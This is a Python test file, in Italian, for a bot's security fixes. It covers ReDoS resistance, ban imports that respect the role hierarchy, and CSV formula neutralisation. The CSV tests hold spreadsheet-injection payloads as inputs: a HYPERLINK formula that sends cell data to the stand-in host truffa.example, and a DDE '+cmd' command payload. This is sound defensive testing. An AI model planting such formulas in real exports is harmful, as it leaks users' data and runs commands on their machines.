"""
tests/test_sicurezza_iniezioni_sc1.py
=====================================
Correzioni di sicurezza SC1 (iniezioni tecniche, #150): ReDoS del bottone «Traduci», ban dell'import JSON sopra la
gerarchia, formule nei CSV, memoria delle regex degli admin, doppio «Accetta» nelle sfide.
Funzioni coperte: SPEC §5.13, §4 (backup), §9 (sfide)
"""
import time

from core import moderazione_traduci as mt


def test_traduci_testo_ostile_non_blocca():
    for testo in (
        "Segnaposto: " + (", , , , , , , " * 20)[:100] + "§",
        ("a" * 10_000),
        (", " * 5_000),
        ("{x} " * 2_500),
    ):
        inizio = time.monotonic()
        mt.riconosci(testo, "it")
        assert time.monotonic() - inizio < 0.2


def test_traduci_modello_con_segnaposti_resta_uguale():
    from core import i18n
    cat = i18n.carica_catalogo()["it"]
    provati = 0
    for chiave, testo in cat.items():
        if not isinstance(testo, str) or "{" not in testo:
            continue
        try:
            scritto = i18n.t(chiave, "it", **{n: "VAL" for n in mt._PLACEHOLDER.findall(testo)})
        except Exception:
            continue
        trovato = mt.riconosci(scritto, "it")
        if trovato is not None and len(set(mt._PLACEHOLDER.findall(testo))) == len(mt._PLACEHOLDER.findall(testo)):
            assert set(trovato[1]) == set(mt._PLACEHOLDER.findall(cat[trovato[0]]))
            provati += 1
    assert provati > 20


# ---------------------------------------------------------------- SC1-2: import dei ban e gerarchia
import asyncio
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock


class _Ruolo:
    def __init__(self, pos):
        self.position = pos

    def __ge__(self, altro):
        return self.position >= altro.position

    def __lt__(self, altro):
        return self.position < altro.position


def _carica_ban(membri: dict, tetto_pos=5, bot_pos=30, owner_id=1):
    from core.backup_struttura_logic import Caricatore
    guild = MagicMock()
    guild.ban = AsyncMock()
    guild.owner_id = owner_id
    guild.me = SimpleNamespace(top_role=_Ruolo(bot_pos))
    guild.get_member = lambda i: membri.get(i)
    dati = {"ban": [{"user_id": i, "motivo": "x"} for i in (*membri, 999)]}
    tetto = None if tetto_pos is None else _Ruolo(tetto_pos)
    c = Caricatore(guild, dati, {"ban"}, pausa=AsyncMock(), tetto=tetto)
    r = asyncio.run(c.esegui())
    return guild, r


def _membro(i, pos):
    return SimpleNamespace(id=i, top_role=_Ruolo(pos))


def test_import_ban_salta_chi_sta_sopra_chi_carica():
    guild, r = _carica_ban({111: _membro(111, 20), 112: _membro(112, 5), 113: _membro(113, 2)})
    bannati = [c.args[0].id for c in guild.ban.call_args_list]
    assert bannati == [113, 999]  # 999 non e' nel server: si banna
    assert r.saltati == 2
    assert any(getattr(n, "chiave", "") == "backup_nota_ban_gerarchia" for n in r.note)
    assert "2" in r.testo("it") and "ban non applicati" in r.testo("it")


def test_import_ban_salta_owner_e_sopra_il_bot():
    guild, r = _carica_ban({1: _membro(1, 1), 50: _membro(50, 40), 51: _membro(51, 30)}, tetto_pos=None)
    assert [c.args[0].id for c in guild.ban.call_args_list] == [999]
    assert r.saltati == 3


# ---------------------------------------------------------------- SC1-3: formule nei CSV
def test_csv_backup_neutralizza_formule():
    import csv
    import io
    from core.backup_struttura_logic import esporta
    pericolosa = '=HYPERLINK("https://truffa.example/?"&A1;"premi")'
    for cosa, riga in (
        ("reazioni", {"emoji": "x", "user_id": 1, "nome": pericolosa}),
        ("ban", {"user_id": 2, "nome": "+cmd|' /C calc'!A0", "motivo": "@SUM(1)"}),
        ("ruoli", {"nome": "-2+3", "colore": 0, "permessi": 0}),
        ("canali", {"nome": "\t=1+1", "topic": "=1+1"}),
    ):
        dati, est = esporta(cosa, "csv", [riga])
        assert est == "csv"
        for r in list(csv.reader(io.StringIO(dati.decode())))[1:]:
            for c in r:
                assert c[:1] not in ("=", "+", "-", "@", "\t", "\r") or c.lstrip("-").isdigit(), f"{cosa}: {c!r}"


def test_csv_verifica_tentativi_neutralizza_formule():
    from core.inviti_export_logic import neutralizza_cella
    import inspect
    from cogs.security import verify
    assert "neutralizza_cella" in inspect.getsource(verify), "il CSV dei tentativi non usa neutralizza_cella"
    assert neutralizza_cella("\t=1") == "'\t=1"
